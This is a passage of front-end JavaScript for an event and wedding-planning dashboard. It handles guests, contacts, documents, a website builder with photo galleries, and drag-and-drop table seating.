                    ).toFixed(2)} MB</small>
                `;
        filesList.appendChild(fileItem);
      });
      uploadedFilesList.style.display = "block";
    }
  }
}

// Global functions for onclick handlers
function deleteGuest(guestName) {
  if (window.dashboard) {
    window.dashboard.currentDeleteGuest = guestName;
    document.getElementById("deleteGuestName").textContent = guestName;
    const deleteModal = new bootstrap.Modal(
      document.getElementById("deleteGuestModal")
    );
    deleteModal.show();
  }
}

function editGuest(guestName) {
  console.log("Editing guest:", guestName);
  // This would typically open an edit modal with pre-filled data
}

function setCurrentCard(cardId) {
  if (window.dashboard) {
    window.dashboard.currentNoteCardId = cardId;
  }
}

function deleteBudgetRow(button) {
  const row = button.closest("tr");
  if (row) {
    row.remove();

    // Show notification
    if (window.dashboard) {
      window.dashboard.showNotification("Budget item deleted!", "success");
    }
  }
}

// Contact Management Functions
function viewContact(contactName) {
  const modal = new bootstrap.Modal(
    document.getElementById("contactDetailsModal")
  );

  // Update modal content with contact details
  document.getElementById("contactFullName").textContent = contactName;
  document.getElementById("uploadContactName").textContent = contactName;

  // Set avatar initial
  const initial = contactName.charAt(0).toUpperCase();
  document.getElementById("contactAvatarLarge").textContent = initial;

  modal.show();
}

function editContact(button) {
  // Get contact data from the row
  const row = button.closest("tr");
  const contactName = row.querySelector("td:nth-child(4) span").textContent;

  // Show add contact modal with pre-filled data
  const modal = new bootstrap.Modal(document.getElementById("addContactModal"));

  // Update modal title for editing
  document.getElementById("addContactModalLabel").textContent = "Edit Contact";

  // Pre-fill form with existing data
  const names = contactName.split(" ");
  document.getElementById("firstName").value = names[0] || "";
  document.getElementById("lastName").value = names.slice(1).join(" ") || "";

  modal.show();
}

function deleteContact(button) {
  const row = button.closest("tr");
  const contactName = row.querySelector("td:nth-child(4) span").textContent;

  if (confirm(`Are you sure you want to delete ${contactName}?`)) {
    row.remove();
    showNotification("Contact deleted successfully", "success");
  }
}

function uploadDocument(contactName) {
  const modal = new bootstrap.Modal(
    document.getElementById("uploadDocumentModal")
  );
  document.getElementById("uploadContactName").textContent = contactName;
  modal.show();
}

function handleAddNewContact() {
  const form = document.getElementById("addContactForm");
  const formData = new FormData(form);

  // Validate form
  if (!form.checkValidity()) {
    form.reportValidity();
    return;
  }

  // Close add contact modal
  const addModal = bootstrap.Modal.getInstance(
    document.getElementById("addContactModal")
  );
  addModal.hide();

  // Show success modal
  setTimeout(() => {
    const successModal = new bootstrap.Modal(
      document.getElementById("contactSuccessModal")
    );
    successModal.show();
  }, 300);

  // Reset form
  form.reset();

  // Reset modal title
  document.getElementById("addContactModalLabel").textContent =
    "Add New Contact";
}

function handleImportContacts() {
  const csvFile = document.getElementById("csvFileInput").files[0];

  if (!csvFile) {
    alert("Please select a CSV file to import.");
    return;
  }

  // Close import modal
  const importModal = bootstrap.Modal.getInstance(
    document.getElementById("importContactModal")
  );
  importModal.hide();

  // Show success notification
  setTimeout(() => {
    showNotification("Contacts imported successfully", "success");
  }, 300);
}

function handleDocumentUpload() {
  const files = document.getElementById("documentFileInput").files;

  if (files.length === 0) {
    alert("Please select files to upload.");
    return;
  }

  // Close upload modal
  const uploadModal = bootstrap.Modal.getInstance(
    document.getElementById("uploadDocumentModal")
  );
  uploadModal.hide();

  // Show success notification
  setTimeout(() => {
    showNotification("Documents uploaded successfully", "success");
  }, 300);

  // Reset file input
  document.getElementById("documentFileInput").value = "";
  document.getElementById("uploadedFilesList").style.display = "none";
}

function editContactFromDetails() {
  // Close details modal
  const detailsModal = bootstrap.Modal.getInstance(
    document.getElementById("contactDetailsModal")
  );
  detailsModal.hide();

  // Show edit modal
  setTimeout(() => {
    const editModal = new bootstrap.Modal(
      document.getElementById("addContactModal")
    );
    document.getElementById("addContactModalLabel").textContent =
      "Edit Contact";
    editModal.show();
  }, 300);
}

function showNotification(message, type = "info") {
  // Create notification element
  const notification = document.createElement("div");
  notification.className = `alert alert-${
    type === "success" ? "success" : "info"
  } alert-dismissible fade show position-fixed`;
  notification.style.cssText =
    "top: 20px; right: 20px; z-index: 9999; min-width: 300px;";
  notification.innerHTML = `
        ${message}
        <button type="button" class="btn-close" data-bs-dismiss="alert" aria-label="Close"></button>
    `;

  document.body.appendChild(notification);

  // Auto remove after 3 seconds
  setTimeout(() => {
    if (notification.parentNode) {
      notification.remove();
    }
  }, 3000);
}

// Document management functions
function showAddDocumentModal() {
  const modal = new bootstrap.Modal(
    document.getElementById("addDocumentModal")
  );
  modal.show();
}

function handleAddDocument() {
  const title = document.getElementById("documentTitle").value;

  if (!title.trim()) {
    alert("Please enter a document title.");
    return;
  }

  // Close modal
  const modal = bootstrap.Modal.getInstance(
    document.getElementById("addDocumentModal")
  );
  modal.hide();

  // Show success notification
  setTimeout(() => {
    showNotification("Document added successfully!", "success");
  }, 300);

  // Reset form
  document.getElementById("documentTitle").value = "";
}

function showImportTemplateModal() {
  const modal = new bootstrap.Modal(
    document.getElementById("importTemplateModal")
  );
  modal.show();
}

function showSelectTemplateModal() {
  const importModal = bootstrap.Modal.getInstance(
    document.getElementById("importTemplateModal")
  );
  importModal.hide();

  setTimeout(() => {
    const selectModal = new bootstrap.Modal(
      document.getElementById("selectTemplateModal")
    );
    selectModal.show();
  }, 300);
}

function handleTemplateImport() {
  const selectedTemplate = document.querySelector(".template-option.selected");

  if (!selectedTemplate) {
    alert("Please select a template.");
    return;
  }

  // Close modal
  const modal = bootstrap.Modal.getInstance(
    document.getElementById("selectTemplateModal")
  );
  modal.hide();

  // Show success notification
  setTimeout(() => {
    showNotification("Template imported successfully!", "success");
  }, 300);
}

// Document detail screen functions
function showDocumentScreen(documentType) {
  console.log("Showing document screen:", documentType);

  // Hide all tab panes first
  const allTabPanes = document.querySelectorAll(".tab-pane");
  allTabPanes.forEach((pane) => {
    pane.classList.remove("show", "active");
    pane.style.display = "none";
  });

  // Show the specific document detail screen
  let screenId;
  switch (documentType) {
    case "proposal":
      screenId = "proposalDetail";
      break;
    case "contract":
      screenId = "contractDetail";
      break;
    case "quote":
      screenId = "quoteDetail";
      break;
    case "invoice":
      screenId = "invoiceDetail";
      break;
    case "payment":
      screenId = "paymentDetail";
      break;
    default:
      screenId = "proposalDetail";
  }

  const documentScreen = document.getElementById(screenId);
  if (documentScreen) {
    documentScreen.style.display = "block";
    documentScreen.classList.add("show", "active");
  }
}

// Back to documents function
function backToDocuments() {
  // Hide all document detail screens
  const documentScreens = [
    "proposalDetail",
    "contractDetail",
    "quoteDetail",
    "invoiceDetail",
    "paymentDetail",
  ];
  documentScreens.forEach((screenId) => {
    const screen = document.getElementById(screenId);
    if (screen) {
      screen.classList.remove("show", "active");
      screen.style.display = "none";
    }
  });

  // Show the documents tab
  const documentsTab = document.getElementById("documents");
  if (documentsTab) {
    documentsTab.style.display = "block";
    documentsTab.classList.add("show", "active");
  }

  // Update the navigation
  const documentsNavLink = document.querySelector('a[href="#documents"]');
  if (documentsNavLink && window.dashboard) {
    window.dashboard.setActiveNavLink(documentsNavLink);
  }
}

// Website functionality
function showCreateWebsiteForm() {
  // Hide all tab panes
  const allTabPanes = document.querySelectorAll(".tab-pane");
  allTabPanes.forEach((pane) => {
    pane.classList.remove("show", "active");
    pane.style.display = "none";
  });

  // Show create website form
  const createWebsiteTab = document.getElementById("createWebsite");
  if (createWebsiteTab) {
    createWebsiteTab.style.display = "block";
    createWebsiteTab.classList.add("show", "active");
  }
}

function backToWebsite() {
  // Hide all screens
  const allTabPanes = document.querySelectorAll(".tab-pane");
  allTabPanes.forEach((pane) => {
    pane.classList.remove("show", "active");
    pane.style.display = "none";
  });

  // Show website tab
  const websiteTab = document.getElementById("website");
  if (websiteTab) {
    websiteTab.style.display = "block";
    websiteTab.classList.add("show", "active");
  }
}

function backToCreateWebsite() {
  // Hide all screens
  const allTabPanes = document.querySelectorAll(".tab-pane");
  allTabPanes.forEach((pane) => {
    pane.classList.remove("show", "active");
    pane.style.display = "none";
  });

  // Show create website form
  const createWebsiteTab = document.getElementById("createWebsite");
  if (createWebsiteTab) {
    createWebsiteTab.style.display = "block";
    createWebsiteTab.classList.add("show", "active");
  }
}

function publishWebsite() {
  // Get form data
  const websiteHeading =
    document.getElementById("websiteHeading").value ||
    "Caroline And Klaus Wedding";
  const eventDate = document.getElementById("eventDate").value || "2024-03-12";
  const venue = document.getElementById("venue").value || "Masia Cabellut";
  const websiteNotes =
    document.getElementById("websiteNotes").value ||
    "Join us for our wedding celebration as we begin our new chapter together.";

  // Update preview with form data
  document.getElementById("previewWebsiteTitle").textContent = websiteHeading;
  document.getElementById("websitePreviewTitle").textContent = websiteHeading;

  // Format date for display
  if (eventDate) {
    const date = new Date(eventDate);
    const formattedDate = date
      .toLocaleDateString("en-GB", {
        day: "2-digit",
        month: "2-digit",
        year: "numeric",
      })
      .replace(/\//g, ".");
    document.getElementById("previewEventDate").textContent = formattedDate;
  }

  document.getElementById("previewVenueName").textContent = venue;
  document.getElementById("previewDescription").textContent = websiteNotes;

  // Update cover image if uploaded
  const coverImage = document.getElementById("coverImage");
  if (coverImage && coverImage.src) {
    document.getElementById("previewCoverImage").src = coverImage.src;
  }

  // Update photo gallery if uploaded
  updatePreviewGallery();

  // Hide all screens
  const allTabPanes = document.querySelectorAll(".tab-pane");
  allTabPanes.forEach((pane) => {
    pane.classList.remove("show", "active");
    pane.style.display = "none";
  });

  // Show website preview
  const websitePreview = document.getElementById("websitePreview");
  if (websitePreview) {
    websitePreview.style.display = "block";
    websitePreview.classList.add("show", "active");
  }

  showNotification("Website published successfully!", "success");
}

function editWebsite() {
  // Go back to create website form
  backToCreateWebsite();
}

function handleCoverImageUpload(event) {
  const file = event.target.files[0];
  if (file) {
    const reader = new FileReader();
    reader.onload = function (e) {
      const coverImage = document.getElementById("coverImage");
      const coverImagePreview = document.getElementById("coverImagePreview");

      coverImage.src = e.target.result;
      coverImagePreview.style.display = "block";
    };
    reader.readAsDataURL(file);
  }
}

function handleGalleryImagesUpload(event) {
  const files = event.target.files;
  if (files.length > 0) {
    const galleryPreview = document.getElementById("galleryPreview");
    galleryPreview.innerHTML = "";
    galleryPreview.style.display = "block";

    // Store uploaded images for preview
    window.uploadedGalleryImages = [];

    Array.from(files).forEach((file, index) => {
      const reader = new FileReader();
      reader.onload = function (e) {
        window.uploadedGalleryImages.push(e.target.result);

        const imgCol = document.createElement("div");
        imgCol.className = "col-3";
        imgCol.innerHTML = `
                    <img src="${e.target.result}" alt="Gallery Image ${
          index + 1
        }" class="img-fluid rounded" style="height: 100px; object-fit: cover;">
                `;
        galleryPreview.appendChild(imgCol);
      };
      reader.readAsDataURL(file);
    });
  }
}

function updatePreviewGallery() {
  const carouselTrack = document.getElementById("photoCarouselTrack");

  if (window.uploadedGalleryImages && window.uploadedGalleryImages.length > 0) {
    carouselTrack.innerHTML = "";

    // Create slides with 4 images per slide
    const imagesPerSlide = 4;
    const totalSlides = Math.ceil(
      window.uploadedGalleryImages.length / imagesPerSlide
    );

    for (let slideIndex = 0; slideIndex < totalSlides; slideIndex++) {
      const slide = document.createElement("div");
      slide.className = `photo-carousel-slide ${
        slideIndex === 0 ? "active" : ""
      }`;

      const row = document.createElement("div");
      row.className = "row g-2";

      for (let i = 0; i < imagesPerSlide; i++) {
        const imageIndex = slideIndex * imagesPerSlide + i;
        if (imageIndex < window.uploadedGalleryImages.length) {
          const imgCol = document.createElement("div");
          imgCol.className = "col-3";
          imgCol.innerHTML = `
                        <img src="${
                          window.uploadedGalleryImages[imageIndex]
                        }" alt="Gallery Image ${
            imageIndex + 1
          }" class="img-fluid rounded">
                    `;
          row.appendChild(imgCol);
        }
      }

      slide.appendChild(row);
      carouselTrack.appendChild(slide);
    }

    // Initialize carousel state
    window.currentSlide = 0;
    window.totalSlides = totalSlides;
    updateCarouselButtons();
  }
}

// Carousel functionality
let currentSlide = 0;
let totalSlides = 1;

function moveCarousel(direction) {
  const slides = document.querySelectorAll(".photo-carousel-slide");
  const track = document.getElementById("photoCarouselTrack");

  if (slides.length === 0) return;

  // Hide current slide
  slides[currentSlide].classList.remove("active");

  // Update current slide index
  currentSlide += direction;

  // Handle wraparound
  if (currentSlide >= slides.length) {
    currentSlide = 0;
  } else if (currentSlide < 0) {
    currentSlide = slides.length - 1;
  }

  // Show new slide
  slides[currentSlide].classList.add("active");

  // Update carousel track position
  const translateX = -currentSlide * 100;
  track.style.transform = `translateX(${translateX}%)`;

  // Update button states
  updateCarouselButtons();
}

function updateCarouselButtons() {
  const prevBtn = document.getElementById("carouselPrev");
  const nextBtn = document.getElementById("carouselNext");
  const slides = document.querySelectorAll(".photo-carousel-slide");

  if (slides.length <= 1) {
    prevBtn.style.display = "none";
    nextBtn.style.display = "none";
  } else {
    prevBtn.style.display = "flex";
    nextBtn.style.display = "flex";
  }
}

// Auto-initialize carousel when page loads
document.addEventListener("DOMContentLoaded", function () {
  updateCarouselButtons();

  // Add keyboard navigation
  document.addEventListener("keydown", function (e) {
    if (e.key === "ArrowLeft") {
      moveCarousel(-1);
    } else if (e.key === "ArrowRight") {
      moveCarousel(1);
    }
  });

  // Initialize seating arrangement drag and drop
  initializeSeatingDragAndDrop();
});

// Seating Arrangement Functions
let tablesData = [];
let canvasData = {
  width: 800,
  height: 600,
  tables: [],
};

function setupSeatingArrangement() {
  const numberOfTables =
    parseInt(document.getElementById("numberOfTables").value) || 6;
  const seatsPerTable =
    parseInt(document.getElementById("seatsPerTable").value) || 10;

  // Hide setup screen and show arrangement grid
  document.getElementById("seatingConfigurationSetup").classList.add("d-none");
  document.getElementById("seatingArrangementGrid").classList.remove("d-none");

  // Generate tables
  generateTables(numberOfTables, seatsPerTable);

  showNotification("Tables created successfully!", "success");
}

function generateTables(numberOfTables, seatsPerTable) {
  const tablesGrid = document.getElementById("tablesGrid");
  tablesGrid.innerHTML = "";
  tablesData = [];

  for (let i = 1; i <= numberOfTables; i++) {
    const tableData = {
      id: i,
      name: `Table ${String(i).padStart(2, "0")}`,
      seats: seatsPerTable,
      type: "rectangle",
      guests: [],
      position: { x: 50 + (i - 1) * 100, y: 50 + (i - 1) * 80 },
    };

    tablesData.push(tableData);

    const tableCard = createTableCard(tableData);
    tablesGrid.appendChild(tableCard);
  }

  // Initialize drag and drop
  initializeSeatingDragAndDrop();
}

function createTableCard(tableData) {
  const col = document.createElement("div");
  col.className = "col-md-6 col-lg-4";

  col.innerHTML = `
        <div class="table-card" data-table-id="${tableData.id}">
            <div class="">
                <div class="d-flex justify-content-between">
                <div>
                    <h6 class="table-title">${tableData.name}</h6>
                    </div>
                    <div>
                    <span class="table-seats">${tableData.seats} Seats</span>
                    <span class="text-success"><i class="fa fa-plus-circle" aria-hidden="true"></i></span>
                    </div>
                </div>
            </div>
           
            <div class="mb-3">
                         <input class="form-control" placeholder="Table Name">
            </div>
            <div class="mb-3">
                <select class="table-type-select form-select" onchange="updateTableType(${
                  tableData.id
                }, this.value)">
                    <option value="rectangle">Rectangle</option>
                    <option value="circle">Circle</option>
                    <option value="square">Square</option>
                </select>
            </div>
            
            <div class="guest-slots" id="guestSlots${tableData.id}">
                ${generateGuestSlots(tableData.seats, tableData.id)}
            </div>
        </div>
    `;

  return col;
}

function generateGuestSlots(numberOfSeats, tableId) {
  let slotsHtml = "";
  for (let i = 0; i < numberOfSeats; i++) {
    slotsHtml += `
            <div class="guest-slot" 
                 data-table-id="${tableId}" 
                 data-slot-index="${i}"
                 ondrop="dropGuest(event)" 
                 ondragover="allowDrop(event)"
                 ondragleave="dragLeave(event)">
                <span class="text-muted">Drag guest here</span>
            </div>
        `;
  }
  return slotsHtml;
}

function updateTableType(tableId, type) {
  const table = tablesData.find((t) => t.id === tableId);
  if (table) {
    table.type = type;
  }
}

// Drag and Drop Functions
function initializeSeatingDragAndDrop() {
  const guestItems = document.querySelectorAll(".guest-item.draggable");

  guestItems.forEach((item) => {
    item.addEventListener("dragstart", function (e) {
      e.dataTransfer.setData(
        "text/plain",
        JSON.stringify({
          name: this.dataset.guest,
          role: this.dataset.role || "",
        })
      );
      this.classList.add("dragging");
    });

    item.addEventListener("dragend", function (e) {
      this.classList.remove("dragging");
    });
  });
}

function allowDrop(event) {
  event.preventDefault();
  event.currentTarget.classList.add("drag-over");
}
this.notesTemplates = [
  {
    id: 1,
    title: "Budget List for Wedding",
    type: "wedding",
    category: "Wedding",
    image:
      "https://images.unsplash.com/photo-1519225421980-715cb0215aed?w=400&h=300&fit=crop&auto=format",
    updatedDate: "26/05/2025",
    eventType: "Wedding",
  },
  {
    id: 2,
    title: "Budget List for Birthday",
    type: "birthday",
    category: "Birthday",
    image:
      "https://images.unsplash.com/photo-1464207687429-7505649dae38?w=400&h=300&fit=crop&auto=format",
    createdDate: "26/05/2025",
    eventType: "Birthday",
  },
];
this.filteredNotesTemplates = [...this.notesTemplates];

// Notes data for detail view
this.notes = [
  {
    id: 1,
    author: "Caroline Forbes",
    initials: "CF",
    date: "26/05/2025",
    content:
      "This vendor was selected for the Johnson wedding on June 14th. Please coordinate setup at the venue by 10:00 AM. Client prefers a pastel-themed arrangement with white roses and eucalyptus. All communication should go through the planner. Payment scheduled 50% upfront, balance on event day.",
    status: "active",
    avatarColor: "#f8a5c2",
  },
  {
    id: 2,
    author: "Klaus Mikaelson",
    initials: "KM",
    date: "25/05/2025",
    content:
      "This vendor was selected for the Johnson wedding on June 14th. Please coordinate setup at the venue by 10:00 AM. Client prefers a pastel-themed arrangement with white roses and eucalyptus. All communication should go through the planner. Payment scheduled 50% upfront, balance on event day.",
    status: "active",
    avatarColor: "#a5b4fc",
  },
];
this.currentNoteId = null;
this.showArchived = false;

function dragLeave(event) {
  event.currentTarget.classList.remove("drag-over");
}

function dropGuest(event) {
  event.preventDefault();
  event.currentTarget.classList.remove("drag-over");

  const guestData = JSON.parse(event.dataTransfer.getData("text/plain"));
  const slot = event.currentTarget;
  const tableId = parseInt(slot.dataset.tableId);
  const slotIndex = parseInt(slot.dataset.slotIndex);

  // Check if slot is already occupied
  if (slot.classList.contains("occupied")) {
    showNotification("This seat is already occupied!", "error");
    return;
  }

  // Update slot content
  slot.innerHTML = `
        <span class="guest-name">${guestData.name}</span>
        ${
          guestData.role
            ? `<span class="guest-role">${guestData.role}</span>`
            : ""
        }
        <i class="fas fa-times remove-guest" onclick="removeGuestFromSeat(this, ${tableId}, ${slotIndex})"></i>
    `;
  slot.classList.add("occupied");

  // Update table data
  const table = tablesData.find((t) => t.id === tableId);
  if (table) {
    if (!table.guests) table.guests = [];
    table.guests[slotIndex] = guestData;
  }

  // Remove guest from available list (optional - you may want to keep them draggable)
  const guestItem = document.querySelector(`[data-guest="${guestData.name}"]`);
  if (guestItem) {
    guestItem.style.opacity = "0.5";
    guestItem.style.pointerEvents = "none";
  }

  showNotification(
    `${guestData.name} assigned to seat successfully!`,
    "success"
  );
}

function removeGuestFromSeat(button, tableId, slotIndex) {
  const slot = button.parentElement;
  const table = tablesData.find((t) => t.id === tableId);

  if (table && table.guests && table.guests[slotIndex]) {
    const guestName = table.guests[slotIndex].name;

    // Remove from table data
    table.guests[slotIndex] = null;

    // Reset slot
    slot.innerHTML = '<span class="text-muted">Drag guest here</span>';
    slot.classList.remove("occupied");

    // Restore guest in available list
    const guestItem = document.querySelector(`[data-guest="${guestName}"]`);
    if (guestItem) {
      guestItem.style.opacity = "1";
      guestItem.style.pointerEvents = "auto";
    }

    showNotification(`${guestName} removed from seat!`, "info");
  }
}

function openLayoutModal() {
  const modal = new bootstrap.Modal(
    document.getElementById("layoutDimensionsModal")
  );
  modal.show();
}

function createLayoutCanvas() {
  const width = parseInt(document.getElementById("layoutWidth").value) || 800;
  const height = parseInt(document.getElementById("layoutHeight").value) || 600;

  canvasData.width = width;
  canvasData.height = height;

  // Hide arrangement grid and show layout canvas
  document.getElementById("seatingArrangementGrid").classList.add("d-none");
  document.getElementById("layoutCanvas").classList.remove("d-none");

  // Setup canvas
  setupLayoutCanvas();

  // Close modal
  const modal = bootstrap.Modal.getInstance(
    document.getElementById("layoutDimensionsModal")
  );
  modal.hide();

  showNotification("Layout canvas created successfully!", "success");
}

function setupLayoutCanvas() {
  const canvas = document.getElementById("layoutCanvasArea");
  canvas.style.width = `${canvasData.width}px`;
  canvas.style.height = `${canvasData.height}px`;

  // Clear existing tables
  canvas.innerHTML = "";

  // Add tables to canvas
  tablesData.forEach((table) => {
    createCanvasTable(table);
  });

  // Update sidebar lists
  updateCanvasTablesList();
  updateCanvasGuestsList();

  // Initialize canvas drag and drop
  initializeCanvasDragAndDrop();
}

function createCanvasTable(tableData) {
  const canvas = document.getElementById("layoutCanvasArea");
  const tableElement = document.createElement("div");

  // Base class
  tableElement.className = `canvas-table ${tableData.type}`;
  tableElement.style.position = "absolute";
  tableElement.style.left = `${tableData.position.x}px`;
  tableElement.style.top = `${tableData.position.y}px`;
  tableElement.dataset.tableId = tableData.id;

  // Count assigned guests
  const assignedGuests = tableData.guests
    ? tableData.guests.filter((g) => g !== null).length
    : 0;

  // Inner HTML
  tableElement.innerHTML = `
    <div class="table-name">${tableData.name}</div>
    <div class="table-seats-count">${assignedGuests}/${tableData.seats}</div>
  `;

  // Style table shape dynamically
  switch (tableData.type) {
    case "circle":
      tableElement.style.width = "100px";
      tableElement.style.height = "100px";
      tableElement.style.borderRadius = "50%";
      tableElement.style.background = "#f8f9fa";
      tableElement.style.border = "2px solid #444";
      break;

    case "square":
      tableElement.style.width = "100px";
      tableElement.style.height = "100px";
      tableElement.style.borderRadius = "6px";
      tableElement.style.background = "#f8f9fa";
      tableElement.style.border = "2px solid #444";
      break;

    case "rectangle":
      tableElement.style.width = "140px";
      tableElement.style.height = "80px";
      tableElement.style.borderRadius = "6px";
      tableElement.style.background = "#f8f9fa";
      tableElement.style.border = "2px solid #444";
      break;

    case "oval":
      tableElement.style.width = "140px";
      tableElement.style.height = "90px";
      tableElement.style.borderRadius = "50%";
      tableElement.style.background = "#f8f9fa";
      tableElement.style.border = "2px solid #444";
      break;

    default:
      tableElement.style.width = "120px";
      tableElement.style.height = "80px";
      tableElement.style.border = "2px solid #444";
      tableElement.style.background = "#f8f9fa";
  }

  // Add to canvas
  canvas.appendChild(tableElement);

  // Make draggable
  makeTableDraggable(tableElement);
}


function makeTableDraggable(element) {
  let isDragging = false;
  let dragOffset = { x: 0, y: 0 };

  element.addEventListener("mousedown", function (e) {
    isDragging = true;
    const rect = element.getBoundingClientRect();
    const canvasRect = element.parentElement.getBoundingClientRect();
    dragOffset.x = e.clientX - rect.left;
    dragOffset.y = e.clientY - rect.top;
    element.classList.add("selected");
  });

  document.addEventListener("mousemove", function (e) {
    if (!isDragging) return;

    const canvas = document.getElementById("layoutCanvasArea");
    const canvasRect = canvas.getBoundingClientRect();

    let newX = e.clientX - canvasRect.left - dragOffset.x;
    let newY = e.clientY - canvasRect.top - dragOffset.y;

    // Constrain to canvas bounds
    newX = Math.max(0, Math.min(newX, canvasData.width - element.offsetWidth));
    newY = Math.max(
      0,
      Math.min(newY, canvasData.height - element.offsetHeight)
    );

    element.style.left = `${newX}px`;
    element.style.top = `${newY}px`;

    // Update table data
    const tableId = parseInt(element.dataset.tableId);
    const table = tablesData.find((t) => t.id === tableId);
    if (table) {
      table.position.x = newX;
      table.position.y = newY;
    }
  });

  document.addEventListener("mouseup", function () {
    if (isDragging) {
      isDragging = false;
      element.classList.remove("selected");
    }
  });
}

function updateCanvasTablesList() {
  const tablesList = document.getElementById("canvasTablesList");
  tablesList.innerHTML = "";

  tablesData.forEach((table) => {
    const assignedGuests = table.guests
      ? table.guests.filter((g) => g !== null).length
      : 0;
    const listItem = document.createElement("div");
    listItem.className = "table-list-item";
    listItem.innerHTML = `
            <div class="table-icon ${table.type}"></div>
            <div class="table-info">
                <div class="table-name">${table.name}</div>
                <div class="table-guests">${assignedGuests}/${table.seats} guests</div>
            </div>
            <i class="fas fa-grip-vertical text-muted"></i>
        `;
    tablesList.appendChild(listItem);
  });
}

function updateCanvasGuestsList() {
  const guestsList = document.getElementById("canvasGuestsList");
  guestsList.innerHTML = "";

  // Get all guests from tables
  const assignedGuests = [];
  tablesData.forEach((table) => {
    if (table.guests) {
      table.guests.forEach((guest, index) => {
        if (guest) {
          assignedGuests.push({
            ...guest,
            table: table.name,
            seat: index + 1,
          });
        }
      });
    }
  });

  assignedGuests.forEach((guest) => {
    const listItem = document.createElement("div");
    listItem.className = "guest-list-canvas-item";
    listItem.innerHTML = `
            <div class="guest-avatar">${guest.name
              .split(" ")
              .map((n) => n[0])
              .join("")
              .slice(0, 2)
              .toUpperCase()}</div>
            <div class="guest-info">
                <div class="guest-name">${guest.name}</div>
                <div class="guest-table text-muted">${guest.table} - Seat ${
      guest.seat
    }</div>
            </div>
            <div class="guest-status confirmed"></div>
        `;
    guestsList.appendChild(listItem);
  });
}

function initializeCanvasDragAndDrop() {
  // Initialize layout sidebar tabs
  document.getElementById("libraryTab").addEventListener("click", function () {
    this.classList.add("active");
    document.getElementById("guestsTab").classList.remove("active");
    document.getElementById("libraryPanel").classList.remove("d-none");
    document.getElementById("guestsPanel").classList.add("d-none");
  });

  document.getElementById("guestsTab").addEventListener("click", function () {
    this.classList.add("active");
    document.getElementById("libraryTab").classList.remove("active");
    document.getElementById("guestsPanel").classList.remove("d-none");
    document.getElementById("libraryPanel").classList.add("d-none");
  });
}

function backToSeatingArrangement() {
  // Hide layout canvas and show arrangement grid
  document.getElementById("layoutCanvas").classList.add("d-none");
  document.getElementById("seatingArrangementGrid").classList.remove("d-none");

  // Update tables with any changes from canvas
  updateCanvasTablesList();
}

// Website Form Gallery Functions
let formGalleryPosition = 0;
const formGalleryItemWidth = 128; // 120px + 8px gap

function moveFormGallery(direction) {
  const galleryGrid = document.getElementById("galleryGrid");
  const galleryItems = galleryGrid.querySelectorAll(".gallery-item");
  const containerWidth = galleryGrid.offsetWidth;
  const maxPosition = Math.max(
    0,
    galleryItems.length * formGalleryItemWidth - containerWidth
  );

  formGalleryPosition += direction * formGalleryItemWidth;
  formGalleryPosition = Math.max(0, Math.min(formGalleryPosition, maxPosition));

  galleryGrid.style.transform = `translateX(-${formGalleryPosition}px)`;

  // Update navigation buttons
  updateFormGalleryButtons();
}

function updateFormGalleryButtons() {
  const prevBtn = document.querySelector(".gallery-prev");
  const nextBtn = document.querySelector(".gallery-next");
  const galleryGrid = document.getElementById("galleryGrid");
  const galleryItems = galleryGrid.querySelectorAll(".gallery-item");
  const containerWidth = galleryGrid.offsetWidth;
  const maxPosition = Math.max(
    0,
    galleryItems.length * formGalleryItemWidth - containerWidth
  );

  // Update button states
  if (formGalleryPosition <= 0) {
    prevBtn.style.opacity = "0.5";
    prevBtn.style.pointerEvents = "none";
  } else {
    prevBtn.style.opacity = "1";
    prevBtn.style.pointerEvents = "auto";
  }

  if (formGalleryPosition >= maxPosition) {
    nextBtn.style.opacity = "0.5";
    nextBtn.style.pointerEvents = "none";
  } else {
    nextBtn.style.opacity = "1";
    nextBtn.style.pointerEvents = "auto";
  }
}

function refreshGalleryImage(button) {
  const galleryItem = button.closest(".gallery-item");
  const img = galleryItem.querySelector("img");

  // Sample wedding images for refresh
  const weddingImages = [
    "https://images.unsplash.com/photo-1465495976277-4387d4b0e4a6?w=150&h=100&fit=crop",
    "https://images.unsplash.com/photo-1606216794074-735e91aa2c92?w=150&h=100&fit=crop",
    "https://images.unsplash.com/photo-1519225421980-715cb0215aed?w=150&h=100&fit=crop",
    "https://images.unsplash.com/photo-1511285560929-80b456fea0bc?w=150&h=100&fit=crop",
    "https://images.unsplash.com/photo-1507003211169-0a1dd7228f2d?w=150&h=100&fit=crop",
    "https://images.unsplash.com/photo-1464207687429-7505649dae38?w=150&h=100&fit=crop",
    "https://images.unsplash.com/photo-1511285560929-80b456fea0bc?w=150&h=100&fit=crop",
    "https://images.unsplash.com/photo-1519741497674-611481863552?w=150&h=100&fit=crop",
  ];

  const randomImage =
    weddingImages[Math.floor(Math.random() * weddingImages.length)];
  img.src = randomImage;

  showNotification("Image refreshed!", "success");
}

function removeGalleryImage(button) {
  const galleryItem = button.closest(".gallery-item");
  const galleryGrid = document.getElementById("galleryGrid");

  galleryItem.style.transform = "scale(0)";
  galleryItem.style.opacity = "0";

  setTimeout(() => {
    galleryItem.remove();
    updateFormGalleryButtons();
    showNotification("Image removed!", "info");
  }, 200);
}

// Initialize gallery navigation on page load
document.addEventListener("DOMContentLoaded", function () {
  updateFormGalleryButtons();

  // Add resize listener for gallery
  window.addEventListener("resize", function () {
    updateFormGalleryButtons();
  });

  // Initialize mobile sidebar functionality
  initializeMobileSidebar();

  // Initialize enhanced animations
  initializeAnimations();
});

// Mobile Sidebar Enhancement
function initializeMobileSidebar() {
  const sidebar = document.getElementById("sidebar");
  const mainContent = document.getElementById("mainContent");
  const sidebarToggleMain = document.getElementById("sidebarToggleMain");
  let sidebarOverlay = null;

  if (!sidebarToggleMain) return;

  // Mobile toggle functionality
  sidebarToggleMain.addEventListener("click", function () {
    sidebar.classList.toggle("show");

    // Create or remove overlay
    if (sidebar.classList.contains("show")) {
      createSidebarOverlay();
    } else {
      removeSidebarOverlay();
    }
  });

  // Create overlay for mobile
  function createSidebarOverlay() {
    if (!sidebarOverlay) {
      sidebarOverlay = document.createElement("div");
      sidebarOverlay.className = "sidebar-overlay";
      sidebarOverlay.style.cssText = `
                position: fixed;
                top: 0;
                left: 0;
                width: 100%;
                height: 100%;
                background: rgba(0, 0, 0, 0.5);
                z-index: 1035;
                opacity: 0;
                transition: opacity 0.3s ease;
            `;
      document.body.appendChild(sidebarOverlay);

      // Animate overlay
      setTimeout(() => {
        sidebarOverlay.style.opacity = "1";
      }, 10);

      // Close on overlay click
      sidebarOverlay.addEventListener("click", function () {
        sidebar.classList.remove("show");
        removeSidebarOverlay();
      });
    }
  }

  function removeSidebarOverlay() {
